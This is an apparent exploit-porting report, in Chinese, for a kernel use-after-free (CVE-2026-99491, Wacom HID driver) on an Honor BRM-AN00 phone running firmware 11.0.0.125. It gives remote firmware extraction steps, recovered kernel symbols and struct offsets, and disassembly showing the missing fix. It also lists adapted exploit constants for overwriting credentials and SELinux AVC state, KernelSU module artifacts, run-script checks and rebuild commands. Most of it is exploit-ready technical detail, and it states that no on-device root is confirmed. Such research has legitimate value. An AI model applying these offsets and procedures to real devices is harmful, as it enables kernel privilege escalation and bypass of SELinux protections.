# CVE-2026-99491 on BRM-AN00 11.0.0.125

日期：2026-12-03  
目标：`BRM-AN00` / `BRM-LGRP1-CHN 11.0.0.125(SP2)`  
内核：`6.18.21-android17-5-gd8d5fa48deb7-abogki586114169-4k`  
结论：**内核仍为 99491 的漏洞形态；已完成静态适配并生成 `exp125`。未在真机运行，不能声称已 root。**

## 1. 固件包

CDN v-id 扫描命中：

```text
https://update.hihonorcdn.com/TDS/data/bl/files/v964269/f1/full/update_full_base.zip
```

| 项 | 值 |
|---|---|
| v-id | `964269` |
| filelist | `https://update.hihonorcdn.com/TDS/data/bl/files/v964269/f1/full/filelist.xml` |
| 文件名 | `update_full_base.zip` |
| zip 大小 | `9,459,462,273` 字节 |
| zip SHA256（filelist 声明；未整包下载复核） | `48F93E978F4C5FB5D249A062F684F4941D5BBD3A6F6033AE014DC5384D24D43F` |
| `packageType` | `full` / `base` |
| `securityPatch` | `2026-11-01` |
| `superFreeSize` | `2,653,945,856` |
| `fileSize`（payload） | `9,459,454,629` |
| Last-Modified | `Thu, 26 Nov 2026 03:03:27 GMT` |

`VERSION.mbn`（zip 内 offset `9459455811`，30 字节，raw-deflate）：

```text
BRM-LGRP1-CHN 11.0.0.125(SP2)
```

`SOFTWARE_VER.mbn`（offset `9459455711`，43 字节，raw-deflate）：

```text
base_version:BRM-AN00-CUST 11.0.0.120(C00)
```

因此这是 `BRM-AN00 11.0.0.120(C00) -> 125(SP2)` 的全量 base 包。

同一构建还有多个 120→125 差分包，均解出相同的 `VERSION.mbn` / `base_version`：

| v-id | 文件 | zip 大小 | SHA256 |
|---|---|---:|---|
| `964261` | `update_base.zip` | 1,719,451,898 | `0F45A2CE5B212C7E58621FCEE4FD5D52AB2E4E7C16F842F682FF22F0E7E8260A` |
| `964263` | `update_base.zip` | 1,718,859,870 | `BD81FC80837D812D58DC74FB6B4FFB44A302A3494670087814173C92B50208E5` |
| `964264` | `update_base.zip` | 1,375,023,170 | `0BEB3019B27F4A9DDE191E33107C4D5998BF7FF14C491B15D2E3531CA85F52A4` |
| `964266` | `update_base.zip` | 98,177,681 | `E3AFE5E432B2C69A6A6CC62C596DC1FAE6D9F2A2A25A2FFE45C9E6CF0B6DC166` |
| `964267` | `update_base.zip` | 65,339,824 | `815B8108391CF452B0F649B446EC20D1C27675E3FD3A2C9BA411662F309D14D4` |
| `964268` | `update_base.zip` | 68,778,648 | `99205AEDED9F1F663AE0893B900F7790A7B3AC442E09C4E827BF626A0A6FC9F9` |

本次内核分析使用全量 `v964269`，不依赖差分包的源镜像。

## 2. 远程抽取 boot/init_boot

没有下载 9.4 GB 整包。只按 `payload_metadata.bin` 的 `InstallOperation` 远程取目标分区：

| 分区 | 压缩数据量 | 解出大小 | SHA256 |
|---|---:|---:|---|
| `boot` | 12,961,912 | 67,108,864 | `07decfb115050c31b1b6cda132f73c1004397610f99950c33054c23099c425c6` |
| `init_boot` | 1,732,664 | 8,388,608 | `3d9677e2e275bcaf91fe19a953c9e2fb24c508664f7953cd95bed4d5efb0b9bc` |

`payload.bin` 的 data offset 是相对 metadata 之后的数据区，绝对 zip offset 为：

```text
828 (payload 起点) + 385612 (metadata) + op.data_offset
```

boot 头为 `ANDROID!` v4，kernel 大小 `43,207,168`，位于 boot 内 offset `4096`：

```text
kernel.bin SHA256 a7b3e18eb1ff00562ed79d5642499d2db2e6fc8726e98eb2e101c88af2bfaa45
Linux version 6.18.21-android17-5-gd8d5fa48deb7-abogki586114169-4k
```

## 3. 内核配置

从 `kernel.bin` 的 `IKCFG_ST` 解出：

```text
CONFIG_UHID=y
CONFIG_HID_WACOM=y
CONFIG_KALLSYMS=y
CONFIG_KALLSYMS_ALL=y
CONFIG_DEBUG_INFO_BTF=y
CONFIG_KASAN_HW_TAGS=y
CONFIG_RANDOMIZE_BASE=y
CONFIG_MODVERSIONS=y
CONFIG_MODULE_SIG_FORCE is not set   # BRM/WKL 6.18.21；6.1.157 BVL/FCP/ROD2 与 5.15.194 PGS 开启了该项
CONFIG_SLAB_FREELIST_RANDOM=y
CONFIG_SLAB_FREELIST_HARDENED=y
CONFIG_SECURITY_SELINUX=y
```

## 4. 99491 修复是否存在

用 `vmlinux-to-elf` 从 kernel.bin 恢复符号：

```text
vmlinux-brm125.elf
kallsyms_num_syms = 144386
kallsyms_names   = 0x16100c0
kallsyms_offsets = 0x18296f0
BTF base         = 0x1b50000
```

关键符号：

| 符号 | 地址 |
|---|---|
| `wacom_remove_shared_data` | `0xffffffc080fc9334` |
| `wacom_remove` | `0xffffffc080fc6204` |
| `input_event_dispose` | `0xffffffc080e25684` |
| `input_event` | `0xffffffc080e257c8` |
| `do_timer_create` | `0xffffffc0803e3624` |
| `prepare_creds` | `0xffffffc080157834` |
| `avc_update_node` | `0xffffffc08022c1e8` |
| `avc_compute_av` | `0xffffffc080172dd0` |
| `selinux_state` | `0xffffffc08299a6f0` |
| `avc_node_cachep` | `0xffffffc081a8cad0` |

BTF 结构偏移：

```text
struct input_dev size 0x640
  sw 0x1c0, event 0x1e0, grab 0x1e8, event_lock 0x1f0
  num_vals 0x5e8, max_vals 0x5ec, vals 0x5f0, inhibited 0x618

struct cred size 0xb8
  uid 0x8, euid 0x18, fsuid 0x20
  cap_permitted 0x38, cap_effective 0x40, cap_bset 0x48

struct task_struct
  real_cred 0x900, cred 0x908, comm 0x918

struct wacom_shared size 0x30
  touch_input 0x10, pen 0x18, touch 0x20
  has_mute_touch_switch 0x28, is_touch_on 0x29

struct avc_node size 0x48
  ae 0x0, ae.avd.seqno 0x18, ae.avd.flags 0x1c
```

`wacom_remove_shared_data` 的反汇编与 117 漏洞版同构：

```text
ffffffc080fc9348: ldr  x21, [x0, #0x1c0]       ; wacom->shared
ffffffc080fc9350: ldr  x9,  [x21, #0x20]       ; shared->touch
ffffffc080fc9378: str  xzr, [x21, #0x20]       ; clear shared->touch
ffffffc080fc9364: ldr  x9,  [x21, #0x18]       ; shared->pen
ffffffc080fc9370: str  xzr, [x21, #0x18]       ; clear shared->pen
```

整个函数没有访问 `[x21, #0x10]`（`shared->touch_input`），也没有 `bl synchronize_rcu`。  
因此销毁 touch sibling 后，`shared->touch_input` 仍然悬空，`wacom_intuos_irq` 的 pad 路径继续使用它。99491 成立。

`wacom_remove_shared_data` 的直接 `bl` 调用点只有一个，在 `wacom_parse_and_register`：

```text
ffffffc080fc8168: adrp x1, #0xffffffc080fc9000
ffffffc080fc816c: add  x1, x1, #0x334          ; x1 = 0xffffffc080fc9334
ffffffc080fc8184: bl   #0xffffffc080c70cb8      ; __devm_add_action
ffffffc080fc8194: bl   #0xffffffc080fc9334      ; error/removal callback
```

117 的对应调用点是 `0xffffffc080fc7060`。BRM 125 仍把该函数注册成 devres 清理动作，remove 路径没有被移除。

## 5. exp125 适配

`exp125.c` 由 `exp117.c` 派生，改动如下：

| 常量 | 117 | BRM 125 |
|---|---|---|
| `TIMER_LINK` | `0xffffffc0803e0460` | `0xffffffc0803e36dc` |
| `TIMER_SITE_LOW` | `0x1e0460` | `0x1e36dc` |
| `CRED_LINK` | `0xffffffc08014dca0` | `0xffffffc080157860` |
| `AVC_LINK` | `0xffffffc0802392f8` | `0xffffffc08022c23c` |
| `SELINUX_LINK` | `0xffffffc08299a6f0` | 不变 |
| AVC trace low | `0x1478dc`, `0x392f8` | `0x172e60`, `0x2c23c` |
| KSU 模板 | `ksu-template-117.ko` | `ksu-template-125.ko` |
| KSU 符号 | `ko_syms-117.txt` | `ko_syms-125.txt` |

`do_timer_create` 内 `bl kmem_cache_alloc` 的返回地址：

```text
ffffffc0803e36d8: bl 0xffffffc08015c53c   ; kmem_cache_alloc_noprof
ffffffc0803e36dc: mov x20, x0             ; TIMER_LINK
```

`prepare_creds` 内对应位置：

```text
ffffffc08015785c: bl 0xffffffc08015c53c
ffffffc080157860: mov x19, x0             ; CRED_LINK
```

`avc_update_node` 内对应位置：

```text
ffffffc08022c238: bl 0xffffffc08015c53c
ffffffc08022c23c: mov x24, x0             ; AVC_LINK
```

`avc_compute_av` 内另一处：

```text
ffffffc080172e5c: bl 0xffffffc08015c53c
ffffffc080172e60: mov x22, x0             ; 第二个 AVC trace low
```

`selinux_state` 仍为 `0xffffffc08299a6f0`；`wacom_remove_shared_data` 和 `input_event_dispose` 的代码逻辑与 117 相同，`input_dev` 偏移也与 BTF 一致，因此 99491 的 fake input_dev 布局不需要改。

## 6. 产物

| 文件 | SHA256 |
|---|---|
| `assets/exp125` | `46cf172399d1ec26394ffba14cef60c3cad0c67b3191eb4dc2a56e5ffd98a6ce` |
| `src/kernelsu/assets/ksu-template-125.ko` | `14acbd46958ea43c7becc1377456ffae7843f4c736455283a2bc378c42d1c2d9` |
| `src/kernelsu/assets/ko_syms-125.txt` | `57ffa303da750613e61cab01468747a33dff20b46890e8b9034f9b325c7af368` |
| `assets/syms-brm125.txt` | `88ca0001a37b4b2f0b0a7714c8e474dd621c09321908f822025106168ec500c3` |
| `vmlinux-brm125.elf` | `a7fd7529cd70b1b50439b7be5f488cb09e5cbfe3b68f47c5193e4a2f0f0fd9df` |
| `native/cve99491/brm125-profile.json` | 供 `syms-brm125.txt` / 后续 app 集成使用的独立配置 |

`ksu-template-125.ko` 由 `ksu-template-117.ko` 复制，只把 `.modinfo` 的 `vermagic=` 替换为 BRM 125 的内核 release；undefined 符号仍由运行时 `ko_patch` 按实际 slide 打补丁。`ko_syms-125.txt` 的 227 个符号全部从 `vmlinux-brm125.elf` 解析到，`ko_patch` 测试结果 `PATCHED=227 MISSING=0`。

静态一致性检查：

```text
$ python3 native/cve99491/verify-brm125.py
PASS TIMER_LINK: 0xffffffc0803e36dc expected 0xffffffc0803e36dc
PASS CRED_LINK: 0xffffffc080157860 expected 0xffffffc080157860
PASS AVC_LINK: 0xffffffc08022c23c expected 0xffffffc08022c23c
PASS SELINUX_LINK: 0xffffffc08299a6f0 expected 0xffffffc08299a6f0
PASS TIMER_SITE_LOW: 0x1e36dc expected 0x1e36dc
PASS AVC trace lows: ['0x172e60', '0x2c23c'] expected ['0x172e60', '0x2c23c']
PASS wacom_remove_shared_data: 0xffffffc080fc9334
```

## 7. 真机运行

```sh
cd /Users/aiden/Desktop/Projects/HOneClick
./scripts/run-real-99491-brm125.sh --check
./scripts/run-real-99491-brm125.sh --run
```

脚本会拒绝以下任一条件不满足的设备：

```text
ro.product.model contains BRM-AN00
uname -r == 6.18.21-android17-5-gd8d5fa48deb7-abogki586114169-4k
shell uid 2000 / u:r:shell:s0
SELinux Enforcing
/dev/uhid exists
rss_stat/trigger writable
trace_pipe_raw readable
shell in uhid + readtracefs groups
no kernelsu module already loaded
```

没有真机时，只能确认到“静态适配完成”，不能确认：

- 本次开机的 KASLR slide；
- shell 在当前 SELinux 策略下能否打开 `/dev/uhid` / 写 tracefs；
- slab 回收/UAF 竞争是否稳定；
- `cred` 写入是否真正命中并拿到 `uid=0`。

## 8. 复现命令

```sh
# 1. filelist / VERSION
curl -A "$UA" -e 'https://www.honor.com/' \
  'https://update.hihonorcdn.com/TDS/data/bl/files/v964269/f1/full/filelist.xml'

# 2. payload metadata
curl -r 828-386439 -A "$UA" -e 'https://www.honor.com/' \
  'https://update.hihonorcdn.com/TDS/data/bl/files/v964269/f1/full/update_full_base.zip' \
  -o payload_metadata.bin

# 3. boot/init_boot
python3 extract_remote_part.py boot boot.img
python3 extract_remote_part.py init_boot init_boot.img

# 4. 恢复符号
vmlinux-to-elf kernel.bin vmlinux-brm125.elf

# 5. 生成模块符号
python3 gen_syms.py

# 6. 编译
ANDROID_NDK_HOME=... sh scripts/build-cve99491.sh
```

本文件只记录静态证据；没有真机 `id` 输出前，不声明 root。
